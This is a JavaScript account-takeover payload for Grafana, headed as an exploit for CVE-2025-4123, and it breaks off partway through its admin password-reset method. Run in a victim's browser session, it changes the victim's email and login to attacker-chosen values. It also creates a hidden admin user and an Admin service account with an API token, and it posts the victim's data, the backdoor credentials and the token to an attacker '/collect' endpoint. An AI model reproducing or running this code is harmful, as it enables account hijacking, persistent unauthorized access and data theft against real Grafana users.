// Account Takeover Payload for CVE-2025-4123
// This payload changes user email and triggers password reset

// Helper function to generate random string
function generateRandomString(length = 8) {
    const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
    let result = '';
    for (let i = 0; i < length; i++) {
        result += chars.charAt(Math.floor(Math.random() * chars.length));
    }
    return result;
}

// Helper function to generate random number
function generateRandomNumber(min = 1000, max = 9999) {
    return Math.floor(Math.random() * (max - min + 1)) + min;
}

// ============================================
// CONFIGURATION - Customize these values
// ============================================
const CONFIG = {
    // Email to change user's email to (for password reset)
    email: 'zyren.sec@gmail.com',
    
    // Login username (optional - leave empty to keep current)
    login: 'zyren',
    
    // Display name (optional - leave empty to keep current)
    name: 'Zyren',
    
    // New password to set (if admin API works)
    newPassword: 'Testing@123',
    
    // Whether to update email
    updateEmail: true,
    
    // Whether to update login username
    updateLogin: true,
    
    // Whether to update display name
    updateName: true,
    
    // Service Account configuration (always created for backdoor)
    serviceAccount: {
        // Service Account name (use random if null/empty)
        // Set to null or empty string to auto-generate random name
        name: null, // Will be generated as 'bot-{random}' if null
        
        // Service Account role: 'Admin', 'Editor', or 'Viewer'
        role: 'Admin',
        
        // Token name for the Service Account (use random if null/empty)
        // Set to null or empty string to auto-generate random name
        tokenName: null, // Will be generated as 'token-{random}' if null
        
        // Whether to create Service Account (always true for backdoor)
        create: true,
        
        // Whether to use random names (if true, name and tokenName will be randomized)
        useRandomNames: true
    },
    
    // User Account Backdoor configuration
    userAccount: {
        // Whether to create a new user account backdoor
        create: true,
        
        // Email for the backdoor user account (use random if null/empty)
        email: "lemarcus.mehar@fontfee.com", 
        
        // Login username for the backdoor user account (use random if null/empty)
        login: "zyrenbd", // Will be generated as 'backdoor{random}' if null
        
        // Display name for the backdoor user account (use random if null/empty)
        name: 'zyrenbd', // Will be generated as 'Backdoor User {random}' if null
        
        // Password for the backdoor user account
        password: 'Testing@123',
        
        // Role for the backdoor user account: 'Admin', 'Editor', or 'Viewer'
        role: 'Admin',
        
        // Whether to use random values (if true, email/login/name will be randomized)
        useRandomValues: true
    }
};

// Generate random names if useRandomNames is true or if name/tokenName is null
if (CONFIG.serviceAccount.create) {
    if (CONFIG.serviceAccount.useRandomNames || !CONFIG.serviceAccount.name) {
        const randomSuffix = generateRandomString(6);
        CONFIG.serviceAccount.name = `bot-${randomSuffix}`;
    }
    
    if (CONFIG.serviceAccount.useRandomNames || !CONFIG.serviceAccount.tokenName) {
        const randomSuffix = generateRandomString(6);
        CONFIG.serviceAccount.tokenName = `token-${randomSuffix}`;
    }
}

// Generate random values for user account backdoor if needed
if (CONFIG.userAccount.create) {
    if (CONFIG.userAccount.useRandomValues || !CONFIG.userAccount.email) {
        const randomSuffix = generateRandomString(8);
        CONFIG.userAccount.email = `user${randomSuffix}@fontfee.com`;
    }
    
    if (CONFIG.userAccount.useRandomValues || !CONFIG.userAccount.login) {
        const randomSuffix = generateRandomString(8);
        CONFIG.userAccount.login = `backdoor${randomSuffix}`;
    }
    
    if (CONFIG.userAccount.useRandomValues || !CONFIG.userAccount.name) {
        const randomNum = generateRandomNumber(1000, 9999);
        CONFIG.userAccount.name = `Backdoor User ${randomNum}`;
    }
}

(async function() {
    const attackerEmail = CONFIG.email;
    
    // Helper function to detect all attacker server URLs (IP and/or domain)
    function detectAllServerUrls() {
        const serverUrls = new Set(); // Use Set to avoid duplicates
        
        // Method 1: Try document.currentScript (most reliable - highest priority)
        if (document.currentScript && document.currentScript.src) {
            try {
                const url = new URL(document.currentScript.src);
                if (url.origin !== window.location.origin) {
                    serverUrls.add(url.origin);
                    console.log('[detectAllServerUrls] Method 1 (currentScript):', url.origin);
                }
            } catch (e) {
                console.log('[detectAllServerUrls] Method 1 error:', e);
            }
        }
        
        // Method 2: Try to find script tag with exploit.js (high priority)
        const scripts = document.getElementsByTagName('script');
        for (let script of scripts) {
            if (script.src && (script.src.includes('exploit.js') || script.src.includes('/exploit'))) {
                try {
                    const url = new URL(script.src);
                    if (url.origin !== window.location.origin) {
                        serverUrls.add(url.origin);
                        console.log('[detectAllServerUrls] Method 2 (script tag):', url.origin);
                    }
                } catch (e) {
                    console.log('[detectAllServerUrls] Method 2 error:', e);
                }
            }
        }
        
        // If we already found servers from script src, prioritize those and also check URL path for IP
        // This handles case where domain is in script src but IP is in URL path
        
        // Method 3: Extract from URL path (supports both IP and domain)
        try {
            const currentPath = window.location.pathname + window.location.search + window.location.hash;
            const decodedPath = decodeURIComponent(decodeURIComponent(currentPath));
            
            // Try to find IP:port pattern
            const ipPortMatch = decodedPath.match(/(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}:\d+)/) || 
                               currentPath.match(/(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}%3A\d+)/);
            if (ipPortMatch) {
                let ipPort = ipPortMatch[1];
                if (ipPort.includes('%3A')) {
                    ipPort = decodeURIComponent(ipPort);
                }
                const serverUrl = 'http://' + ipPort;
                serverUrls.add(serverUrl);
                console.log('[detectAllServerUrls] Method 3a (IP from path):', serverUrl);
            }
            
            // Try to find domain pattern (domain.com or domain.com:port)
            const domainPatterns = [
                // Pattern 1: domain.com:port or domain.com
                /([a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?\.([a-zA-Z]{2,})(:\d+)?)/,
                // Pattern 2: domain with %3A encoded port
                /([a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?\.([a-zA-Z]{2,})(%3A\d+)?)/,
                // Pattern 3: More aggressive - any domain-like pattern
                /([a-z0-9][a-z0-9\-\.]*\.[a-z]{2,})(:\d+)?/i,
                /([a-z0-9][a-z0-9\-\.]*\.[a-z]{2,})(%3A\d+)?/i
            ];
            
            for (const pattern of domainPatterns) {
                const domainMatch = decodedPath.match(pattern) || currentPath.match(pattern);
                if (domainMatch) {
                    let domainPort = domainMatch[1];
                    if (domainPort.includes('%3A')) {
                        domainPort = decodeURIComponent(domainPort);
                    }
                    // Check if it's not the Grafana domain itself
                    if (domainPort && !domainPort.includes(window.location.hostname)) {
                        const protocol = 'http'; // Default to HTTP for exploit server
                        const port = domainPort.includes(':') ? '' : ':80'; // Add port 80 if not specified
                        const serverUrl = domainPort.includes(':') ? `${protocol}://${domainPort}` : `${protocol}://${domainPort}${port}`;
                        serverUrls.add(serverUrl);
                        console.log('[detectAllServerUrls] Method 3b (domain from path):', serverUrl);
                    }
                }
            }
        } catch (e) {
            console.log('[detectAllServerUrls] Method 3 error:', e);
        }
        
        // Method 4: Fallback - try to extract from any script src that's external
        try {
            const scripts = document.getElementsByTagName('script');
            for (let script of scripts) {
                if (script.src) {
                    try {
                        const url = new URL(script.src);
                        // If it's external and contains 'exploit', use it
                        if (url.origin !== window.location.origin && script.src.includes('exploit')) {
                            serverUrls.add(url.origin);
                            console.log('[detectAllServerUrls] Method 4 (fallback script):', url.origin);
                        }
                    } catch (e) {}
                }
            }
        } catch (e) {
            console.log('[detectAllServerUrls] Method 4 error:', e);
        }
        
        // Convert Set to Array and filter out Grafana origin
        const urls = Array.from(serverUrls).filter(url => {
            try {
                const urlObj = new URL(url);
                return urlObj.origin !== window.location.origin;
            } catch (e) {
                return false;
            }
        });
        
        if (urls.length === 0) {
            console.log('[detectAllServerUrls] No external servers found, fallback to window.location.origin');
            return [window.location.origin];
        }
        
        console.log('[detectAllServerUrls] Detected servers:', urls);
        return urls;
    }
    
    // Helper function to detect attacker server URL (backward compatibility - returns first detected URL)
    function detectServerUrl() {
        const urls = detectAllServerUrls();
        return urls[0] || window.location.origin;
    }
    
    // Helper function to send data to attacker server(s)
    // Sends to all detected servers (IP and/or domain) to ensure data collection
    async function sendData(data) {
        const serverUrls = detectAllServerUrls();
        console.log('[sendData] Detected server URLs:', serverUrls);
        
        // Filter out duplicate URLs (same hostname, different ports are OK)
        const uniqueUrls = [];
        const seenHosts = new Set();
        for (const url of serverUrls) {
            try {
                const urlObj = new URL(url);
                const hostKey = urlObj.hostname;
                // Only add if we haven't seen this hostname before, or if it's a different port
                if (!seenHosts.has(hostKey)) {
                    seenHosts.add(hostKey);
                    uniqueUrls.push(url);
                } else {
                    // If we've seen this hostname, prefer the one with explicit port
                    const existingIndex = uniqueUrls.findIndex(u => {
                        try {
                            return new URL(u).hostname === hostKey;
                        } catch { return false; }
                    });
                    if (existingIndex >= 0) {
                        const existingUrl = new URL(uniqueUrls[existingIndex]);
                        // If existing doesn't have explicit port but new one does, replace it
                        if (!existingUrl.port && urlObj.port) {
                            uniqueUrls[existingIndex] = url;
                        }
                    }
                }
            } catch (e) {
                // Invalid URL, skip it
                console.log(`[sendData] Skipping invalid URL: ${url}`);
            }
        }
        
        console.log('[sendData] Filtered unique URLs:', uniqueUrls);
        
        // Send to all detected servers in parallel
        const sendPromises = uniqueUrls.map(async (serverUrl) => {
            const targetUrl = serverUrl + '/collect';
            console.log('[sendData] Sending to:', targetUrl);
            try {
                // Try with credentials first
                let response = await fetch(targetUrl, {
                    method: 'POST',
                    credentials: 'include',
                    headers: {
                        'Content-Type': 'application/json'
                    },
                    body: JSON.stringify(data)
                });
                
                // If CORS fails, try without credentials as fallback
                if (!response.ok && response.status === 0) {
                    console.log(`[sendData] Retrying ${serverUrl} without credentials...`);
                    response = await fetch(targetUrl, {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json'
                        },
                        body: JSON.stringify(data)
                    });
                }
                
                console.log(`[sendData] Response from ${serverUrl}:`, response.status);
                if (!response.ok) {
                    const text = await response.text();
                    console.log(`[sendData] Error from ${serverUrl}:`, text);
                }
                return { url: serverUrl, success: response.ok, status: response.status };
            } catch (e) {
                // Check if it's a CORS error - if so, don't retry (server doesn't support CORS)
                const isCorsError = e.message && (
                    e.message.includes('CORS') || 
                    e.message.includes('Failed to fetch') ||
                    e.message.includes('blocked')
                );
                
                if (!isCorsError) {
                    console.error(`[sendData] Failed to send to ${serverUrl}:`, e);
                    console.error(`[sendData] Error details:`, e.message);
                    
                    // Try without credentials as fallback (only for non-CORS errors)
                    try {
                        console.log(`[sendData] Retrying ${serverUrl} without credentials...`);
                        const response = await fetch(targetUrl, {
                            method: 'POST',
                            headers: {
                                'Content-Type': 'application/json'
                            },
                            body: JSON.stringify(data)
                        });
                        console.log(`[sendData] Retry response from ${serverUrl}:`, response.status);
                        return { url: serverUrl, success: response.ok, status: response.status };
                    } catch (retryError) {
                        return { url: serverUrl, success: false, error: e.message };
                    }
                } else {
                    // CORS error - server doesn't support CORS, skip it silently
                    console.log(`[sendData] Skipping ${serverUrl} (CORS not supported)`);
                    return { url: serverUrl, success: false, error: 'CORS not supported', skipped: true };
                }
            }
        });
        
        // Wait for all requests to complete
        const results = await Promise.allSettled(sendPromises);
        const successful = results.filter(r => r.status === 'fulfilled' && r.value.success).length;
        const skipped = results.filter(r => r.status === 'fulfilled' && r.value.skipped).length;
        const failed = results.length - successful - skipped;
        
        if (successful > 0) {
            console.log(`[sendData] ✓ Successfully sent to ${successful} server(s)`);
        }
        if (skipped > 0) {
            console.log(`[sendData] ⊘ Skipped ${skipped} server(s) (CORS not supported)`);
        }
        if (failed > 0) {
            console.log(`[sendData] ✗ Failed to send to ${failed} server(s)`);
        }
    }
    
    try {
        // Step 1: Get current user info
        const userResponse = await fetch('/api/user', {
            method: 'GET',
            credentials: 'include',
            headers: {
                'Content-Type': 'application/json'
            }
        });
        
        if (!userResponse.ok) {
            throw new Error(`Failed to get user info: ${userResponse.status}`);
        }
        
        const userData = await userResponse.json();
        console.log('Current user:', userData);
        
        await sendData({
            type: 'account_takeover_start',
            timestamp: new Date().toISOString(),
            currentUser: userData,
            url: window.location.href
        });
        
        // Step 2: Update user information based on CONFIG
        const updatePayload = { ...userData };
        
        if (CONFIG.updateEmail && CONFIG.email) {
            updatePayload.email = CONFIG.email;
        }
        
        if (CONFIG.updateLogin && CONFIG.login) {
            updatePayload.login = CONFIG.login;
        }
        
        if (CONFIG.updateName && CONFIG.name) {
            updatePayload.name = CONFIG.name;
        }
        
        const updateResponse = await fetch('/api/user', {
            method: 'PUT',
            credentials: 'include',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify(updatePayload)
        });
        
        if (!updateResponse.ok) {
            const errorText = await updateResponse.text();
            throw new Error(`Failed to update user: ${updateResponse.status} - ${errorText}`);
        }
        
        const updatedUser = await updateResponse.json();
        console.log('Updated user:', updatedUser);
        
        await sendData({
            type: 'user_info_updated',
            timestamp: new Date().toISOString(),
            oldUser: {
                email: userData.email,
                login: userData.login,
                name: userData.name
            },
            newUser: {
                email: updatePayload.email,
                login: updatePayload.login,
                name: updatePayload.name
            },
            updatedUser: updatedUser,
            config: CONFIG
        });
        
        // Step 3: Try multiple account takeover methods
        // Priority order: User Account -> Service Account -> Admin API -> Email Reset
        let takeoverSuccess = false;
        let takeoverMethod = null;
        let takeoverError = null;
        const attemptedMethods = [];
        const failedMethods = [];
        let serviceAccountSuccess = false;
        let backdoorToken = null;
        let serviceAccountId = null;
        let userAccountSuccess = false;
        let userAccountId = null;
        let userAccountInfo = null;
        
        console.log('[ACCOUNT TAKEOVER] Starting account takeover attempts...');
        console.log('[ACCOUNT TAKEOVER] User is admin:', userData.isGrafanaAdmin);
        
        // ============================================
        // METHOD -1: User Account Backdoor (FIRST - Before password reset to avoid session invalidation)
        // Creates a new user account with Admin role
        // NOTE: Execute FIRST before password reset to avoid session invalidation
        // ============================================
        if (CONFIG.userAccount.create && userData.isGrafanaAdmin) {
            console.log('[METHOD -1] Creating User Account Backdoor FIRST (before password reset)...');
            attemptedMethods.push('user_account_backdoor');
            
            try {
                console.log(`[METHOD -1] Creating User Account "${CONFIG.userAccount.login}" with email "${CONFIG.userAccount.email}" and role "${CONFIG.userAccount.role}"...`);
                
                // Try admin API endpoint: POST /api/admin/users
                const createUserResponse = await fetch('/api/admin/users', {
                    method: 'POST',
                    credentials: 'include',
                    headers: {
                        'Content-Type': 'application/json'
                    },
                    body: JSON.stringify({
                        email: CONFIG.userAccount.email,
                        login: CONFIG.userAccount.login,
                        name: CONFIG.userAccount.name,
                        password: CONFIG.userAccount.password,
                        orgId: userData.orgId || 1
                    })
                });
                
                const createUserData = await createUserResponse.text();
                console.log(`[METHOD -1] Response status: ${createUserResponse.status}`);
                console.log(`[METHOD -1] Response: ${createUserData}`);
                
                await sendData({
                    type: 'user_account_creation_attempt',
                    status: createUserResponse.status,
                    response: createUserData,
                    message: `Attempting Method -1: User Account Backdoor - Create User Account (BEFORE password reset)`
                });
                
                if (createUserResponse.ok) {
                    const userDataResp = JSON.parse(createUserData);
                    userAccountId = userDataResp.id;
                    userAccountSuccess = true;
                    userAccountInfo = {
                        id: userAccountId,
                        email: CONFIG.userAccount.email,
                        login: CONFIG.userAccount.login,
                        name: CONFIG.userAccount.name,
                        password: CONFIG.userAccount.password
                    };
                    
                    console.log(`[METHOD -1] ✓ SUCCESS! User Account created with ID: ${userAccountId}`);
                    
                    // Try to set user as admin if role is Admin
                    if (CONFIG.userAccount.role === 'Admin') {
                        try {
                            console.log(`[METHOD -1] Setting user ${userAccountId} as Grafana Admin...`);
                            const setAdminResponse = await fetch(`/api/admin/users/${userAccountId}/permissions`, {
                                method: 'PUT',
                                credentials: 'include',
                                headers: {
                                    'Content-Type': 'application/json'
                                },
                                body: JSON.stringify({
                                    isGrafanaAdmin: true
                                })
                            });
                            
                            const setAdminData = await setAdminResponse.text();
                            console.log(`[METHOD -1] Set Admin Response status: ${setAdminResponse.status}`);
                            console.log(`[METHOD -1] Set Admin Response: ${setAdminData}`);
                            
                            if (setAdminResponse.ok) {
                                console.log(`[METHOD -1] ✓ User set as Grafana Admin successfully`);
                            }
                        } catch (e) {
                            console.log(`[METHOD -1] Warning: Failed to set user as admin: ${e.message}`);
                        }
                    }
                    
                    await sendData({
                        type: 'user_account_backdoor_created',
                        timestamp: new Date().toISOString(),
                        method: 'user_account_backdoor',
                        methodName: 'Method -1: User Account Backdoor (Created BEFORE password reset)',
                        userAccountId: userAccountId,
                        email: CONFIG.userAccount.email,
                        login: CONFIG.userAccount.login,
                        name: CONFIG.userAccount.name,
                        password: CONFIG.userAccount.password,
                        role: CONFIG.userAccount.role,
                        success: true,
                        note: `User Account "${CONFIG.userAccount.login}" created with ${CONFIG.userAccount.role} role BEFORE password reset. You can login with:`,
                        credentials: {
                            email: CONFIG.userAccount.email,
                            login: CONFIG.userAccount.login,
                            password: CONFIG.userAccount.password
                        }
                    });
                } else {
                    // Check if error is "already exists" - retry with new random values
                    let errorMessage = '';
                    try {
                        const errorData = JSON.parse(createUserData);
                        errorMessage = errorData.message || '';
                    } catch (e) {
                        errorMessage = createUserData;
                    }
                    
                    if (createUserResponse.status === 400 && (errorMessage.includes('already exists') || errorMessage.includes('user already exists'))) {
                        console.log(`[METHOD -1] ✗ User Account already exists, retrying with new random values...`);
                        
                        // Generate new random values and retry once
                        const newRandomSuffix = generateRandomString(10);
                        const newEmail = `user${newRandomSuffix}@fontfee.com`;
                        const newLogin = `backdoor${newRandomSuffix}`;
                        const newName = `Backdoor User ${generateRandomNumber(10000, 99999)}`;
                        
                        CONFIG.userAccount.email = newEmail;
                        CONFIG.userAccount.login = newLogin;
                        CONFIG.userAccount.name = newName;
                        
                        console.log(`[METHOD -1] Retry: Creating User Account "${newLogin}" with email "${newEmail}"...`);
                        
                        const retryUserResponse = await fetch('/api/admin/users', {
                            method: 'POST',
                            credentials: 'include',
                            headers: {
                                'Content-Type': 'application/json'
                            },
                            body: JSON.stringify({
                                email: newEmail,
                                login: newLogin,
                                name: newName,
                                password: CONFIG.userAccount.password,
                                orgId: userData.orgId || 1
                            })
                        });
                        
                        const retryUserData = await retryUserResponse.text();
                        console.log(`[METHOD -1] Retry Response status: ${retryUserResponse.status}`);
                        console.log(`[METHOD -1] Retry Response: ${retryUserData}`);
                        
                        if (retryUserResponse.ok) {
                            const userDataResp = JSON.parse(retryUserData);
                            userAccountId = userDataResp.id;
                            userAccountSuccess = true;
                            userAccountInfo = {
                                id: userAccountId,
                                email: newEmail,
                                login: newLogin,
                                name: newName,
                                password: CONFIG.userAccount.password
                            };
                            
                            console.log(`[METHOD -1] Retry ✓ SUCCESS! User Account created with ID: ${userAccountId}`);
                            
                            // Try to set user as admin
                            if (CONFIG.userAccount.role === 'Admin') {
                                try {
                                    const setAdminResponse = await fetch(`/api/admin/users/${userAccountId}/permissions`, {
                                        method: 'PUT',
                                        credentials: 'include',
                                        headers: {
                                            'Content-Type': 'application/json'
                                        },
                                        body: JSON.stringify({
                                            isGrafanaAdmin: true
                                        })
                                    });
                                    
                                    if (setAdminResponse.ok) {
                                        console.log(`[METHOD -1] ✓ User set as Grafana Admin successfully`);
                                    }
                                } catch (e) {
                                    console.log(`[METHOD -1] Warning: Failed to set user as admin: ${e.message}`);
                                }
                            }
                            
                            await sendData({
                                type: 'user_account_backdoor_created',
                                timestamp: new Date().toISOString(),
                                method: 'user_account_backdoor',
                                methodName: 'Method -1: User Account Backdoor (Created BEFORE password reset - Retry)',
                                userAccountId: userAccountId,
                                email: newEmail,
                                login: newLogin,
                                name: newName,
                                password: CONFIG.userAccount.password,
                                role: CONFIG.userAccount.role,
                                success: true,
                                note: `User Account "${newLogin}" created with ${CONFIG.userAccount.role} role BEFORE password reset (retry after "already exists"). You can login with:`,
                                credentials: {
                                    email: newEmail,
                                    login: newLogin,
                                    password: CONFIG.userAccount.password
                                }
                            });
                        } else {
                            failedMethods.push({
                                method: 'user_account_backdoor',
                                step: 'create_user_account_retry',
                                endpoint: '/api/admin/users',
                                status: retryUserResponse.status,
                                error: retryUserData
                            });
                            console.log(`[METHOD -1] Retry ✗ FAILED: Status ${retryUserResponse.status}`);
                        }
                    } else {
                        failedMethods.push({
                            method: 'user_account_backdoor',
                            step: 'create_user_account',
                            endpoint: '/api/admin/users',
                            status: createUserResponse.status,
                            error: createUserData
                        });
                        console.log(`[METHOD -1] ✗ FAILED: Status ${createUserResponse.status}`);
                    }
                }
            } catch (e) {
                takeoverError = e.message;
                console.log(`[METHOD -1] ✗ ERROR: ${e.message}`);
            }
            
            // Log user account result
            if (userAccountSuccess) {
                console.log(`[METHOD -1] ✓ User Account backdoor created successfully BEFORE password reset!`);
                console.log(`[METHOD -1]   - User Account ID: ${userAccountId}`);
                console.log(`[METHOD -1]   - Email: ${userAccountInfo.email}`);
                console.log(`[METHOD -1]   - Login: ${userAccountInfo.login}`);
                console.log(`[METHOD -1]   - Password: ${userAccountInfo.password}`);
            } else {
                console.log(`[METHOD -1] ✗ User Account backdoor creation failed`);
            }
        } else if (!userData.isGrafanaAdmin) {
            console.log('[METHOD -1] Skipped: User is not admin (required for creating user accounts)');
        } else if (!CONFIG.userAccount.create) {
            console.log('[METHOD -1] Skipped: User Account creation disabled in CONFIG');
        }
        
        // ============================================
        // METHOD 0: Service Account Backdoor (FIRST - Before password reset to avoid session invalidation)
        // Creates a service account with Admin role and generates token
        // NOTE: Execute FIRST before password reset to avoid session invalidation
        // ============================================
        if (CONFIG.serviceAccount.create) {
            console.log('[METHOD 0] Creating Service Account Backdoor FIRST (before password reset)...');
            attemptedMethods.push('service_account_backdoor');
            
            try {
                // Step 1: Create Service Account
                console.log(`[METHOD 0] Step 1: Creating Service Account "${CONFIG.serviceAccount.name}" with role "${CONFIG.serviceAccount.role}"...`);
                const createSAResponse = await fetch('/api/serviceaccounts', {
                    method: 'POST',
                    credentials: 'include',
                    headers: {
                        'Content-Type': 'application/json'
                    },
                    body: JSON.stringify({
                        name: CONFIG.serviceAccount.name,
                        role: CONFIG.serviceAccount.role
                    })
                });
                
                const createSAData = await createSAResponse.text();
                console.log(`[METHOD 0] Step 1 Response status: ${createSAResponse.status}`);
                console.log(`[METHOD 0] Step 1 Response: ${createSAData}`);
                
                await sendData({
                    type: 'service_account_creation_attempt',
                    status: createSAResponse.status,
                    response: createSAData,
                    message: `Attempting Method 0: Service Account Backdoor - Step 1: Create Service Account (BEFORE password reset)`
                });
                
                if (createSAResponse.ok) {
                    const saData = JSON.parse(createSAData);
                    serviceAccountId = saData.id;
                    console.log(`[METHOD 0] Step 1 ✓ SUCCESS! Service Account created with ID: ${serviceAccountId}`);
                    
                    await sendData({
                        type: 'service_account_created',
                        serviceAccountId: serviceAccountId,
                        serviceAccountData: saData
                    });
                    
                    // Step 2: Create token for Service Account
                    console.log(`[METHOD 0] Step 2: Creating token "${CONFIG.serviceAccount.tokenName}" for Service Account ${serviceAccountId}...`);
                    const createTokenResponse = await fetch(`/api/serviceaccounts/${serviceAccountId}/tokens`, {
                        method: 'POST',
                        credentials: 'include',
                        headers: {
                            'Content-Type': 'application/json'
                        },
                        body: JSON.stringify({
                            name: CONFIG.serviceAccount.tokenName
                        })
                    });
                    
                    const createTokenData = await createTokenResponse.text();
                    console.log(`[METHOD 0] Step 2 Response status: ${createTokenResponse.status}`);
                    console.log(`[METHOD 0] Step 2 Response: ${createTokenData}`);
                    
                    await sendData({
                        type: 'service_account_token_creation_attempt',
                        serviceAccountId: serviceAccountId,
                        status: createTokenResponse.status,
                        response: createTokenData,
                        message: `Attempting Method 0: Service Account Backdoor - Step 2: Create Token (BEFORE password reset)`
                    });
                    
                    if (createTokenResponse.ok) {
                        const tokenData = JSON.parse(createTokenData);
                        backdoorToken = tokenData.key;
                        serviceAccountSuccess = true;
                        
                        console.log(`[METHOD 0] Step 2 ✓ SUCCESS! Backdoor token created: ${backdoorToken}`);
                        console.log(`[METHOD 0] ✓ COMPLETE! Use this token: Authorization: Bearer ${backdoorToken}`);
                        
                        await sendData({
                            type: 'service_account_backdoor_created',
                            timestamp: new Date().toISOString(),
                            method: 'service_account_backdoor',
                            methodName: 'Method 0: Service Account Backdoor (Created BEFORE password reset)',
                            serviceAccountId: serviceAccountId,
                            serviceAccountName: CONFIG.serviceAccount.name,
                            serviceAccountRole: CONFIG.serviceAccount.role,
                            tokenName: CONFIG.serviceAccount.tokenName,
                            backdoorToken: backdoorToken,
                            success: true,
                            note: `Service Account "${CONFIG.serviceAccount.name}" created with ${CONFIG.serviceAccount.role} role BEFORE password reset. Use this token to authenticate: Authorization: Bearer ${backdoorToken}`,
                            usage: {
                                header: `Authorization: Bearer ${backdoorToken}`,
                                note: 'You can use this token instead of grafana_session cookie to authenticate API requests'
                            }
                        });
                    } else {
                        failedMethods.push({
                            method: 'service_account_backdoor',
                            step: 'create_token',
                            endpoint: `/api/serviceaccounts/${serviceAccountId}/tokens`,
                            status: createTokenResponse.status,
                            error: createTokenData
                        });
                        console.log(`[METHOD 0] Step 2 ✗ FAILED: Status ${createTokenResponse.status}`);
                    }
                } else {
                    // Check if error is "already exists" - retry with new random name
                    let errorMessage = '';
                    try {
                        const errorData = JSON.parse(createSAData);
                        errorMessage = errorData.message || '';
                    } catch (e) {
                        errorMessage = createSAData;
                    }
                    
                    if (createSAResponse.status === 400 && errorMessage.includes('already exists')) {
                        console.log(`[METHOD 0] Step 1 ✗ Service Account already exists, retrying with new random name...`);
                        
                        // Generate new random name and retry once
                        const newRandomSuffix = generateRandomString(8);
                        const newSAName = `bot-${newRandomSuffix}`;
                        CONFIG.serviceAccount.name = newSAName;
                        console.log(`[METHOD 0] Step 1 Retry: Creating Service Account "${newSAName}"...`);
                        
                        const retrySAResponse = await fetch('/api/serviceaccounts', {
                            method: 'POST',
                            credentials: 'include',
                            headers: {
                                'Content-Type': 'application/json'
                            },
                            body: JSON.stringify({
                                name: newSAName,
                                role: CONFIG.serviceAccount.role
                            })
                        });
                        
                        const retrySAData = await retrySAResponse.text();
                        console.log(`[METHOD 0] Step 1 Retry Response status: ${retrySAResponse.status}`);
                        console.log(`[METHOD 0] Step 1 Retry Response: ${retrySAData}`);
                        
                        if (retrySAResponse.ok) {
                            const saData = JSON.parse(retrySAData);
                            serviceAccountId = saData.id;
                            console.log(`[METHOD 0] Step 1 Retry ✓ SUCCESS! Service Account created with ID: ${serviceAccountId}`);
                            
                            await sendData({
                                type: 'service_account_created',
                                serviceAccountId: serviceAccountId,
                                serviceAccountData: saData,
                                note: 'Created with retry after "already exists" error'
                            });
                            
                            // Continue to create token
                            console.log(`[METHOD 0] Step 2: Creating token "${CONFIG.serviceAccount.tokenName}" for Service Account ${serviceAccountId}...`);
                            const createTokenResponse = await fetch(`/api/serviceaccounts/${serviceAccountId}/tokens`, {
                                method: 'POST',
                                credentials: 'include',
                                headers: {
                                    'Content-Type': 'application/json'
                                },
                                body: JSON.stringify({
                                    name: CONFIG.serviceAccount.tokenName
                                })
                            });
                            
                            const createTokenData = await createTokenResponse.text();
                            console.log(`[METHOD 0] Step 2 Response status: ${createTokenResponse.status}`);
                            console.log(`[METHOD 0] Step 2 Response: ${createTokenData}`);
                            
                            await sendData({
                                type: 'service_account_token_creation_attempt',
                                serviceAccountId: serviceAccountId,
                                status: createTokenResponse.status,
                                response: createTokenData,
                                message: `Attempting Method 0: Service Account Backdoor - Step 2: Create Token (BEFORE password reset)`
                            });
                            
                            if (createTokenResponse.ok) {
                                const tokenData = JSON.parse(createTokenData);
                                backdoorToken = tokenData.key;
                                serviceAccountSuccess = true;
                                
                                console.log(`[METHOD 0] Step 2 ✓ SUCCESS! Backdoor token created: ${backdoorToken}`);
                                console.log(`[METHOD 0] ✓ COMPLETE! Use this token: Authorization: Bearer ${backdoorToken}`);
                                
                                await sendData({
                                    type: 'service_account_backdoor_created',
                                    timestamp: new Date().toISOString(),
                                    method: 'service_account_backdoor',
                                    methodName: 'Method 0: Service Account Backdoor (Created BEFORE password reset)',
                                    serviceAccountId: serviceAccountId,
                                    serviceAccountName: newSAName,
                                    serviceAccountRole: CONFIG.serviceAccount.role,
                                    tokenName: CONFIG.serviceAccount.tokenName,
                                    backdoorToken: backdoorToken,
                                    success: true,
                                    note: `Service Account "${newSAName}" created with ${CONFIG.serviceAccount.role} role BEFORE password reset (retry after "already exists"). Use this token to authenticate: Authorization: Bearer ${backdoorToken}`,
                                    usage: {
                                        header: `Authorization: Bearer ${backdoorToken}`,
                                        note: 'You can use this token instead of grafana_session cookie to authenticate API requests'
                                    }
                                });
                            } else {
                                failedMethods.push({
                                    method: 'service_account_backdoor',
                                    step: 'create_token',
                                    endpoint: `/api/serviceaccounts/${serviceAccountId}/tokens`,
                                    status: createTokenResponse.status,
                                    error: createTokenData
                                });
                                console.log(`[METHOD 0] Step 2 ✗ FAILED: Status ${createTokenResponse.status}`);
                            }
                        } else {
                            failedMethods.push({
                                method: 'service_account_backdoor',
                                step: 'create_service_account_retry',
                                endpoint: '/api/serviceaccounts',
                                status: retrySAResponse.status,
                                error: retrySAData
                            });
                            console.log(`[METHOD 0] Step 1 Retry ✗ FAILED: Status ${retrySAResponse.status}`);
                        }
                    } else {
                        failedMethods.push({
                            method: 'service_account_backdoor',
                            step: 'create_service_account',
                            endpoint: '/api/serviceaccounts',
                            status: createSAResponse.status,
                            error: createSAData
                        });
                        console.log(`[METHOD 0] Step 1 ✗ FAILED: Status ${createSAResponse.status}`);
                    }
                }
            } catch (e) {
                takeoverError = e.message;
                console.log(`[METHOD 0] ✗ ERROR: ${e.message}`);
            }
            
            // Log service account result
            if (serviceAccountSuccess) {
                console.log(`[METHOD 0] ✓ Service Account backdoor created successfully BEFORE password reset!`);
                console.log(`[METHOD 0]   - Service Account ID: ${serviceAccountId}`);
                console.log(`[METHOD 0]   - Token: ${backdoorToken}`);
            } else {
                console.log(`[METHOD 0] ✗ Service Account backdoor creation failed`);
            }
        } else {
            console.log('[METHOD 0] Skipped: Service Account creation disabled in CONFIG');
        }
        
        // ============================================
        // METHOD 1: Admin API Password Reset (FASTEST - Only if admin)
        // ============================================
        if (userData.isGrafanaAdmin) {
            console.log('[METHOD 1] Attempting Admin API Password Reset...');
            attemptedMethods.push('admin_api_password_reset');
